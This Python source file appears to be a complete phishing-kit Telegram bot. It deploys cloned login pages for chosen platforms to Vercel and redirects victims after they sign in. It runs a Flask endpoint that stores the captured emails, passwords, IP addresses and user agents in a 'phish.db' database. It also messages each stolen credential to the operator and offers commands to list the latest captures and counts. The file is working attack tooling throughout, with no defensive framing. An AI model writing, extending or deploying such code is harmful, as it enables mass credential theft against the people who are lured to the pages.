# language: Python 3.11, file: bot.py, target: Render from GitHub
# .env loaded via python-dotenv; interactive /start flow asks platform then redirect.
import os, sqlite3, datetime, asyncio, threading, pathlib
from dotenv import load_dotenv
from flask import Flask, request, jsonify
from telegram import Update
from telegram.ext import (Application, CommandHandler, ContextTypes,
                          ConversationHandler, MessageHandler, filters)
from vercel_deploy import deploy_page

load_dotenv()

BOT_TOKEN     = os.environ["BOT_TOKEN"]
VERCEL_TOKEN  = os.environ["VERCEL_TOKEN"]
INGEST_URL    = os.environ["INGEST_URL"]
INGEST_KEY    = os.environ["INGEST_KEY"]
DEF_REDIRECT  = os.environ.get("DEFAULT_REDIRECT", "https://www.google.com")
PORT          = int(os.environ.get("PORT", 8080))
PAGES_DIR     = pathlib.Path(__file__).parent / "pages"

conn = sqlite3.connect("phish.db", check_same_thread=False)
conn.executescript("""
CREATE TABLE IF NOT EXISTS projects (
  user_id INTEGER, platform TEXT, url TEXT, redirect TEXT,
  created TEXT, PRIMARY KEY(user_id, platform));
CREATE TABLE IF NOT EXISTS captures (
  id INTEGER PRIMARY KEY AUTOINCREMENT, user_id INTEGER, platform TEXT,
  ts TEXT, ip TEXT, ua TEXT, email TEXT, password TEXT);
""")
conn.commit()

flask_app = Flask(__name__)
bot_app: Application = None

# ---------- Flask ingest (Vercel serverless functions POST here) ----------
@flask_app.route("/ingest", methods=["POST"])
def ingest():
    if request.headers.get("x-ingest-key") != INGEST_KEY:
        return jsonify(ok=False), 403
    d = request.get_json(silent=True) or {}
    uid, plat = int(d.get("user_id", 0)), d.get("platform", "?")
    conn.execute("INSERT INTO captures (user_id,platform,ts,ip,ua,email,password) "
                 "VALUES (?,?,?,?,?,?,?)",
                 (uid, plat, d.get("ts"), d.get("ip"), d.get("ua"),
                  d.get("email"), d.get("password")))
    conn.commit()
    _notify(uid, plat, d)
    return jsonify(ok=True)

@flask_app.route("/health", methods=["GET"])
def health():
    return "ok", 200

def _notify(uid: int, plat: str, d: dict):
    if bot_app is None: return
    text = (f"🎯 {plat} capture\n📧 {d.get('email')}\n🔑 {d.get('password')}\n"
            f"🌐 {d.get('ip')}\n🕒 {d.get('ts')}")
    asyncio.run_coroutine_threadsafe(bot_app.bot.send_message(uid, text), bot_app.loop)

# ---------- Conversation flow ----------
CHOOSE_PLATFORM, ENTER_REDIRECT, CONFIRM = range(3)

def platforms() -> list[str]:
    """Return available platform folder names, or raise a message that surfaces in Telegram."""
    if not PAGES_DIR.exists():
        raise RuntimeError(
            f"pages dir missing at {PAGES_DIR} — commit pages/<platform>/index.html")
    found = sorted(p.name for p in PAGES_DIR.iterdir() if p.is_dir())
    if not found:
        raise RuntimeError(
            f"pages dir empty at {PAGES_DIR} — needs <platform>/index.html subdirs")
    return found

async def cmd_start(upd: Update, ctx: ContextTypes.DEFAULT_TYPE):
    try:
        plats = platforms()
    except RuntimeError as e:
        await upd.message.reply_text(f"⚠️ config error: {e}")
        return ConversationHandler.END
    listing = "\n".join(f"{i+1}. {p}" for i, p in enumerate(plats))
    await upd.message.reply_text(
        f"Pick a platform (send number or name):\n{listing}")
    ctx.user_data["platforms"] = plats
    return CHOOSE_PLATFORM

async def choose_platform(upd: Update, ctx: ContextTypes.DEFAULT_TYPE):
    plats = ctx.user_data.get("platforms", [])
    txt = upd.message.text.strip().lower()
    pick = None
    if txt.isdigit() and 1 <= int(txt) <= len(plats):
        pick = plats[int(txt) - 1]
    elif txt in plats:
        pick = txt
    if not pick:
        return await upd.message.reply_text(
            f"not recognized. pick from: {', '.join(plats)}")
    ctx.user_data["platform"] = pick
    await upd.message.reply_text(
        f"Platform: {pick}\nNow send the URL users should land on after login "
        f"(or send 'default' for {DEF_REDIRECT}):")
    return ENTER_REDIRECT

async def enter_redirect(upd: Update, ctx: ContextTypes.DEFAULT_TYPE):
    txt = upd.message.text.strip()
    url = DEF_REDIRECT if txt.lower() == "default" else txt
    if not (url.startswith("http://") or url.startswith("https://")):
        return await upd.message.reply_text("send a full http(s) URL or 'default'.")
    ctx.user_data["redirect"] = url
    await upd.message.reply_text(
        f"deploy {ctx.user_data['platform']} → redirect to {url} ?\n"
        f"send 'yes' to deploy, 'no' to cancel.")
    return CONFIRM

async def confirm(upd: Update, ctx: ContextTypes.DEFAULT_TYPE):
    if upd.message.text.strip().lower() not in ("yes", "y"):
        await upd.message.reply_text("cancelled. /start to try again.")
        return ConversationHandler.END

    uid      = upd.effective_user.id
    plat     = ctx.user_data["platform"]
    redirect = ctx.user_data["redirect"]

    existing = conn.execute("SELECT url FROM projects WHERE user_id=? AND platform=?",
                            (uid, plat)).fetchone()
    if existing:
        await upd.message.reply_text(
            f"already live: {existing[0]}\nuse /mine to see it, /redeploy {plat} to refresh.")
        return ConversationHandler.END

    await upd.message.reply_text(f"deploying {plat} to Vercel…")
    try:
        url = await asyncio.to_thread(
            deploy_page, plat, uid, INGEST_URL, INGEST_KEY, redirect, VERCEL_TOKEN)
    except Exception as e:
        await upd.message.reply_text(f"deploy failed: {e}")
        return ConversationHandler.END

    conn.execute("INSERT OR REPLACE INTO projects (user_id,platform,url,redirect,created) "
                 "VALUES (?,?,?,?,?)",
                 (uid, plat, url, redirect, datetime.datetime.utcnow().isoformat()))
    conn.commit()
    await upd.message.reply_text(
        f"✅ live: {url}\nredirect: {redirect}\ncaptures push here.")
    return ConversationHandler.END

async def cmd_cancel(upd: Update, ctx: ContextTypes.DEFAULT_TYPE):
    await upd.message.reply_text("cancelled.")
    return ConversationHandler.END

# ---------- Utility commands ----------
async def cmd_mine(upd: Update, ctx: ContextTypes.DEFAULT_TYPE):
    rows = conn.execute("SELECT platform,url,redirect FROM projects WHERE user_id=?",
                        (upd.effective_user.id,)).fetchall()
    if not rows: return await upd.message.reply_text("nothing deployed — /start")
    await upd.message.reply_text(
        "\n".join(f"{p}: {u} → {r}" for p, u, r in rows))

async def cmd_latest(upd: Update, ctx: ContextTypes.DEFAULT_TYPE):
    rows = conn.execute("SELECT platform,ts,email,password FROM captures "
                        "WHERE user_id=? ORDER BY id DESC LIMIT 10",
                        (upd.effective_user.id,)).fetchall()
    if not rows: return await upd.message.reply_text("no captures yet")
    await upd.message.reply_text("\n".join(f"{p} {ts}\n  {e} / {pw}" for p,ts,e,pw in rows))

async def cmd_stats(upd: Update, ctx: ContextTypes.DEFAULT_TYPE):
    n = conn.execute("SELECT COUNT(*) FROM captures WHERE user_id=?",
                     (upd.effective_user.id,)).fetchone()[0]
    await upd.message.reply_text(f"captures: {n}")

async def cmd_platforms(upd: Update, ctx: ContextTypes.DEFAULT_TYPE):
    try:
        plats = platforms()
    except RuntimeError as e:
        return await upd.message.reply_text(f"⚠️ {e}")
    await upd.message.reply_text("available:\n" + "\n".join(f"  {p}" for p in plats))

async def cmd_redeploy(upd: Update, ctx: ContextTypes.DEFAULT_TYPE):
    if not ctx.args:
        return await upd.message.reply_text("usage: /redeploy <platform>")
    plat = ctx.args[0].lower()
    uid  = upd.effective_user.id
    row = conn.execute("SELECT redirect FROM projects WHERE user_id=? AND platform=?",
                       (uid, plat)).fetchone()
    if not row:
        return await upd.message.reply_text("not deployed yet — /start")
    redirect = row[0]
    await upd.message.reply_text(f"redeploying {plat}…")
    try:
        url = await asyncio.to_thread(
            deploy_page, plat, uid, INGEST_URL, INGEST_KEY, redirect, VERCEL_TOKEN)
    except Exception as e:
        return await upd.message.reply_text(f"failed: {e}")
    conn.execute("UPDATE projects SET url=?, created=? WHERE user_id=? AND platform=?",
                 (url, datetime.datetime.utcnow().isoformat(), uid, plat))
    conn.commit()
    await upd.message.reply_text(f"✅ refreshed: {url}")

# ---------- Boot ----------
def run_flask():
    flask_app.run(host="0.0.0.0", port=PORT, threaded=True)

def main():
    global bot_app
    bot_app = Application.builder().token(BOT_TOKEN).build()

    conv = ConversationHandler(
        entry_points=[CommandHandler("start", cmd_start)],
        states={
            CHOOSE_PLATFORM: [MessageHandler(filters.TEXT & ~filters.COMMAND, choose_platform)],
            ENTER_REDIRECT:  [MessageHandler(filters.TEXT & ~filters.COMMAND, enter_redirect)],
            CONFIRM:         [MessageHandler(filters.TEXT & ~filters.COMMAND, confirm)],
        },
        fallbacks=[CommandHandler("cancel", cmd_cancel)],
        allow_reentry=True,
    )
    bot_app.add_handler(conv)
    for name, fn in [("mine", cmd_mine), ("latest", cmd_latest),
                     ("stats", cmd_stats), ("platforms", cmd_platforms),
                     ("redeploy", cmd_redeploy)]:
        bot_app.add_handler(CommandHandler(name, fn))

    threading.Thread(target=run_flask, daemon=True).start()
    bot_app.run_polling()

if __name__ == "__main__":
    main()